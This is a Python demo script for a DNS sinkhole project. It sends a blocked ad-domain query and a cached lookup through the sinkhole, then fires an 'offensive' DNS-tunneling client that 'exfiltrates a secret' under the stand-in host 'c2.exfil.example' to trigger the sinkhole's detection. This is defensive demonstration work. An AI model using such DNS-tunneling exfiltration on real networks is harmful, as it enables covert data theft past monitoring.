#!/usr/bin/env python3
"""Scripted end-to-end demo of the DNS sinkhole.

Starts the sinkhole in-process on a loopback port, drives real UDP queries
through it (a blocked ad domain, a cached repeat, a real lookup), fires the
offensive tunneling client at it, then prints the stats the README quotes. Run:

    python samples/demo_run.py

Requires outbound DNS for the "allowed" lookup; everything else is offline.
"""

from __future__ import annotations

import asyncio
import os
import socket
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from dnslib import QTYPE, DNSRecord

from core.config import ROOT, SinkholeConfig
from dns_sinkhole import Sinkhole
from offensive.tunnel import send as tunnel_send

HOST, PORT = "127.0.0.1", 8853


def _query(name: str, qtype: str = "A", timeout: float = 3.0):
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        sock.sendto(DNSRecord.question(name, qtype).pack(), (HOST, PORT))
        try:
            data, _ = sock.recvfrom(65535)
        except socket.timeout:
            return None
    return DNSRecord.parse(data)


def _first_a(record) -> str:
    for rr in (record.rr if record else []):
        if rr.rtype == QTYPE.A:
            return str(rr.rdata)
    return "-"


def main() -> int:
    config = SinkholeConfig(host=HOST, port=PORT)
    config.db_path = os.path.join(ROOT, "data", "demo.db")
    if os.path.exists(config.db_path):
        os.remove(config.db_path)
    sinkhole = Sinkhole(config)

    loop = asyncio.new_event_loop()
    thread = threading.Thread(
        target=lambda: (asyncio.set_event_loop(loop),
                        loop.run_until_complete(sinkhole.serve_forever())),
        daemon=True)
    thread.start()
    time.sleep(0.5)  # let the listener bind

    print(f"Sinkhole up on {HOST}:{PORT} with {len(sinkhole.blocklist)} block rules.\n")

    print("1) Blocked ad domain (ads.doubleclick.net):")
    print(f"   -> {_first_a(_query('ads.doubleclick.net'))}  (expected 0.0.0.0)\n")

    print("2) Real lookup (example.com), then a cached repeat:")
    t0 = time.perf_counter()
    _query("example.com")
    t1 = time.perf_counter()
    _query("example.com")
    t2 = time.perf_counter()
    print(f"   -> first {1000*(t1-t0):.1f} ms (upstream), "
          f"repeat {1000*(t2-t1):.1f} ms (cache)\n")

    print("3) Offensive: exfiltrate a secret over DNS tunneling:")
    result = tunnel_send(b"the quick brown fox jumps over the lazy dog " * 3,
                         "c2.exfil.example", host=HOST, port=PORT)
    print(f"   -> sent {result.sent} tunneling queries under {result.domain}\n")

    time.sleep(0.3)
    s = sinkhole.store.stats()
    print("Stats:")
    print(f"   total={s['total']} blocked={s['blocked']} "
          f"({s['block_rate']*100:.0f}%) cached={s['cached']} "
          f"allowed={s['allowed']} alerts={s['alert_count']}")
    print(f"   cache hit ratio (resolver): {sinkhole.resolver.cache.stats()['hit_ratio']}")
    if s["recent_alerts"]:
        a = s["recent_alerts"][0]
        print(f"   alert: [{a['kind']}] {a['domain']} -> {a['detail']}")

    sinkhole.close()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
